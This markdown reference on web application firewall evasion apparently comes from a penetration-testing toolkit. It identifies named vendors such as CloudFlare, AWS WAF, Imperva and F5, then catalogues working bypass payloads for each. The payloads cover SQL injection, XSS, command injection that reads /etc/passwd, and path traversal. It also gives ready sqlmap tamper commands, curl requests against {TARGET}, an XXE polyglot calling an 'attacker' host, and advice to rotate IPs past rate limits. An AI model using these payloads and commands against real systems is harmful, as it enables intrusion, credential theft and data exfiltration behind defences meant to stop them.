# WAF Evasion Reference

Comprehensive reference for WAF bypass techniques, payload catalogs, and tool configurations.

## WAF Detection Signatures

| WAF Vendor | Primary Detection | Secondary Detection | Headers | Cookies | Response Code | Confidence |
|-----------|-------------------|---------------------|---------|---------|---------------|------------|
| CloudFlare | `server: cloudflare` | `cf-ray` header present | `cf-ray`, `cf-cache-status` | `__cfduid`, `cf_clearance` | 403 (challenge), 503 | High |
| AWS WAF | `x-amzn-requestid` | Generic 403 body, no server header | `x-amzn-requestid`, `x-amz-apigw-id` | — | 403 | Medium |
| Akamai | `server: AkamaiGHost` | Reference ID in error body | `x-akamai-*` | `akamai_*` | 403 | High |
| ModSecurity | Error body contains `ModSecurity` | Apache/Nginx + specific 403 format | — | — | 403 | Medium |
| Imperva/Incapsula | `x-iinfo` header | `x-cdn: Imperva`, incident ID in body | `x-iinfo` | `visid_incap_*`, `incap_ses_*` | 403 | High |
| F5 BIG-IP ASM | `server: BigIP` | `BIGipServer` cookie | — | `BIGipServer*`, `TS*` | 403 | High |
| Sucuri | `server: Sucuri/Cloudproxy` | `x-sucuri-id`, sucuri.net in body | `x-sucuri-id`, `x-sucuri-cache` | `sucuri_cloudproxy_*` | 403 | High |
| Barracuda | `server: Barracuda` | Barracuda branded block page | — | `barra_counter_session` | 403 | High |
| Fortinet FortiWeb | `server: FortiWeb` | Fortinet branded block | — | `FORTIWAFSID` | 403 | High |
| Citrix NetScaler | `via: NS-CACHE` | `cneonction` typo header | `via` | `NSC_*`, `citrix_ns_id` | 403 | Medium |
| Cloudfront | `server: CloudFront`, `x-amz-cf-id` | `x-amz-cf-pop` | `x-amz-cf-id` | — | 403 | High |
| Azure WAF | `x-ms-*` headers | Azure Front Door indicators | `x-azure-ref` | — | 403 | Medium |

## Bypass Techniques by WAF Vendor

### CloudFlare

**Technique 1: Unicode Normalization**
```
Original:  ' OR 1=1--
Bypassed:  %EF%BC%87 OR 1%EF%BC%9D1--
```
CloudFlare normalizes some Unicode but misses fullwidth characters in certain rule sets.

**Technique 2: Chunked Transfer Encoding**
Split payloads across HTTP chunks. CloudFlare inspects reassembled body but some edge cases slip through with chunk extensions.

**Technique 3: HTTP/2 Header Manipulation**
HTTP/2 preserves header case. Some CloudFlare rules assume lowercase normalization.
```
Transfer-Encoding: chunked  (blocked)
transfer-encoding: chunked  (may bypass in HTTP/2)
```

**Technique 4: JSON Body Injection**
For API endpoints behind CloudFlare:
```json
{"query": "1' UNION/**/SELECT/**/1,2,3--"}
```
CloudFlare's SQL injection rules are weaker for JSON body inspection than URL parameters.

**Technique 5: Path-Based Bypass**
```
/api/v1/users?id=1  (inspected)
/api/v1/users;id=1  (path parameter, may bypass)
```

### AWS WAF

**Technique 1: Comment Insertion**
```
Original:  UNION SELECT
Bypassed:  UN/**/ION SEL/**/ECT
```

**Technique 2: Newline Injection**
```
Original:  UNION SELECT
Bypassed:  UNION%0aSELECT
```

**Technique 3: Case Variation**
```
Original:  UNION SELECT
Bypassed:  uNiOn SeLeCt
```

**Technique 4: JSON SQL Injection**
```json
{"id": "1' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--"}
```

### ModSecurity CRS

**Paranoia Level 1 (default):**
```
Original:  ' OR 1=1--
Bypassed:  ' /*\!50000OR*/ 1=1--
```

**Paranoia Level 2:**
```
Original:  UNION SELECT
Bypassed:  /*\!50000UNION*//*\!50000SELECT*/
```

**Paranoia Level 3-4:**
Significantly harder. Try:
- Alternative SQL syntax (`HAVING 1=1` instead of `WHERE 1=1`)
- Stacked queries with encoding
- Time-based blind instead of UNION

### Imperva

**Technique 1: Large Cookie Header**
```bash
curl -H "Cookie: $(python3 -c "print('A'*8000)")" "{TARGET}/?id=1' UNION SELECT 1--"
```
Oversized headers can cause Imperva to skip inspection.

**Technique 2: Double URL Encoding**
```
Original:  ' UNION SELECT
Bypassed:  %2527%2520UNION%2520SELECT
```

**Technique 3: Multipart Form-Data**
```
Content-Type: multipart/form-data; boundary=----
------
Content-Disposition: form-data; name="id"

1' UNION SELECT 1,2,3--
------
```

### F5 BIG-IP ASM

**Technique 1: Parameter Pollution**
```
GET /page?id=1&id=' UNION SELECT 1--
```
F5 may inspect first parameter, application may use last.

**Technique 2: Non-Standard Content-Type**
```bash
curl -X POST -H "Content-Type: application/x-www-form-urlencoded; charset=ibm037" \
  -d "id=%F1%7D%40%E4%D5%C9%D6%D5%40%E2%C5%D3%C5%C3%E3%40%F1%5D%F2%5D%F3%60%60" {TARGET}
```

## SQLMap Tamper Script Reference

| WAF | Primary Tampers | Secondary Tampers | Full Command |
|-----|----------------|-------------------|--------------|
| CloudFlare | `charunicodeescape,between` | `randomcase,percentage` | `sqlmap --tamper=charunicodeescape,between,randomcase --random-agent --delay=3` |
| AWS WAF | `space2comment,randomcase` | `between,equaltolike` | `sqlmap --tamper=space2comment,randomcase,between --random-agent --delay=2` |
| ModSecurity CRS PL1 | `space2comment,between` | `randomcase,percentage` | `sqlmap --tamper=space2comment,between,randomcase --random-agent --delay=3` |
| ModSecurity CRS PL2+ | `versionedmorekeywords` | `halfversionedmorekeywords,charencode` | `sqlmap --tamper=versionedmorekeywords,charencode --technique=T --delay=5` |
| Imperva | `charencode,chardoubleencode` | `randomcase,space2plus` | `sqlmap --tamper=charencode,chardoubleencode,randomcase --random-agent --delay=3` |
| F5 BIG-IP | `space2mssqlblank,randomcase` | `multiplespaces,sp_password` | `sqlmap --tamper=space2mssqlblank,randomcase --random-agent --delay=3` |
| Akamai | `space2comment,charunicodeescape` | `between,randomcase` | `sqlmap --tamper=space2comment,charunicodeescape,between --random-agent --delay=3` |
| Sucuri | `between,randomcase` | `space2comment,charencode` | `sqlmap --tamper=between,randomcase,space2comment --random-agent --delay=2` |
| Barracuda | `space2plus,randomcase` | `between,percentage` | `sqlmap --tamper=space2plus,randomcase,between --random-agent --delay=3` |
| Unknown/Generic | `between,randomcase,space2comment` | `charencode` | `sqlmap --tamper=between,randomcase,space2comment --random-agent --delay=3` |

## Encoding Chain Recipes

### Recipe: CloudFlare SQLi Bypass
**Target:** CloudFlare WAF
**Original:** `' UNION SELECT username,password FROM users--`
**Chain:** Mixed case → Comment insertion → Unicode quotes
**Result:** `＇ uNiOn/**/SeLeCt username,password FrOm users--`

### Recipe: AWS WAF XSS Bypass
**Target:** AWS WAF
**Original:** `<script>alert(document.cookie)</script>`
**Chain:** Case variation → Event handler alternative → Encoding
**Result:** `<details/open/ontoggle=alert(document.cookie)>`

### Recipe: ModSecurity CRS SQLi Bypass
**Target:** ModSecurity CRS PL1-2
**Original:** `' OR 1=1-- -`
**Chain:** MySQL version comment → Whitespace variation
**Result:** `'/*\!50000OR*/1=1-- -`

### Recipe: Imperva Command Injection Bypass
**Target:** Imperva WAF
**Original:** `; cat /etc/passwd`
**Chain:** Double URL encode → Newline injection
**Result:** `%0a%2563%2561%2574%2520%252f%2565%2574%2563%252f%2570%2561%2573%2573%2577%2564`

### Recipe: Generic Multi-WAF SQLi Bypass
**Target:** Unknown WAF
**Original:** `' UNION SELECT 1,2,3--`
**Chain:** Comment + Case + Encoding
**Result:** `'%20uN/**/iOn%20sEl/**/EcT%201,2,3--`

## Polyglot Payloads

### SQLi Polyglots
```
1. SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
2. -1' AND 1=IF(2>1,BENCHMARK(5000000,MD5('A')),0)--
3. 1' /*\!50000AND*/ /*\!50000BENCHMARK*/(/*\!50000999999*/,SHA1(1337))--
4. 1'AND(SELECT*FROM(SELECT(SLEEP(5)))a)--+-
5. '||(SELECT extractvalue(xmltype('<?xml version="1.0"?><a xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://attacker/"/></a>'),'/l')FROM dual)||'
```

### XSS Polyglots
```
1. jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//
2. "><img src=x onerror=alert(1)//
3. <svg/onload=alert(1)>
4. <details/open/ontoggle=alert(1)>
5. javascript:alert()//<\!--</title></style></textarea></script></xmp>
```

### Command Injection Alternatives
```
1. ;{cmd}        → %0a{cmd}       (newline instead of semicolon)
2. |{cmd}        → ||{cmd}        (OR operator)
3. `{cmd}`       → $(cmd)         (command substitution)
```

### Path Traversal Alternatives
```
1. ../           → ..%2f           (URL encoded slash)
2. ../           → ..%252f         (double URL encoded)
3. ../           → ..%c0%af        (overlong UTF-8)
4. ../           → ....//          (double dot with extra chars)
```

## Rate Limit Behavior Reference

| WAF | Default Rate Limit | Ban Duration | Reset Behavior | Detection Method | Bypass |
|-----|-------------------|--------------|----------------|------------------|--------|
| CloudFlare | Configurable (default: none) | 1-86400 sec (configurable) | Timer-based | Status 429 or challenge | Stay below threshold, use header rotation |
| AWS WAF | Configurable rate-based rules | Until rate drops below threshold | Sliding window | 403 with rate limit indicator | Distribute across IPs/sessions |
| Akamai | Configurable | Configurable (typically 5-30 min) | Timer-based | 403 with Akamai reference | Slow scan, session rotation |
| ModSecurity | `SecRequestBodyLimit`, custom rules | Connection reset or 403 | Per-rule | 403 with rule ID | Stay below threshold |
| Imperva | Auto-detected threshold | Dynamic (escalating) | Behavioral | 403 + CAPTCHA escalation | Very slow scan, behavioral mimicry |
| F5 BIG-IP | Configurable | Session-based | Session expiry | 403 or redirect | New session per N requests |
| Sucuri | Auto-detected | Temporary IP block | Timer-based | 403 with Sucuri block page | IP rotation |
| Barracuda | Configurable | IP block (configurable) | Timer or manual | 403 with Barracuda block | Slow scan, IP rotation |

## Content-Type Tricks

Different WAFs inspect different Content-Types:

| WAF | Inspects JSON Body | Inspects XML Body | Inspects Multipart | Weakest Content-Type |
|-----|-------------------|-------------------|-------------------|---------------------|
| CloudFlare | Yes | Yes | Partial | `application/octet-stream` |
| AWS WAF | Partial | Partial | Minimal | `text/plain` |
| ModSecurity | Config-dependent | Config-dependent | Config-dependent | Non-standard charset |
| Imperva | Yes | Yes | Partial | Multipart with large boundary |
| F5 BIG-IP | Yes | Yes | Yes | Non-standard charset encoding |

**Technique:** Submit payloads in the Content-Type least inspected by the detected WAF.

## HTTP Parameter Pollution Reference

When duplicate parameters are sent, different servers use different values:

| Technology | Behavior | WAF Inspection |
|-----------|----------|---------------|
| ASP.NET | Concatenates: `id=1,2` | Most WAFs inspect first value |
| PHP | Uses last value | Most WAFs inspect first value |
| Python/Flask | Uses first value | Matches WAF behavior |
| Java/Tomcat | Uses first value | Matches WAF behavior |
| Ruby/Rails | Uses last value | Most WAFs inspect first value |
| Node.js/Express | Array: `[1, 2]` | WAF may not parse array |

**Exploitation:** If WAF inspects first value and backend uses last (PHP, Rails), send:
```
GET /page?id=1&id=' UNION SELECT 1--
```
WAF sees `id=1` (clean), PHP uses `id=' UNION SELECT 1--` (malicious).
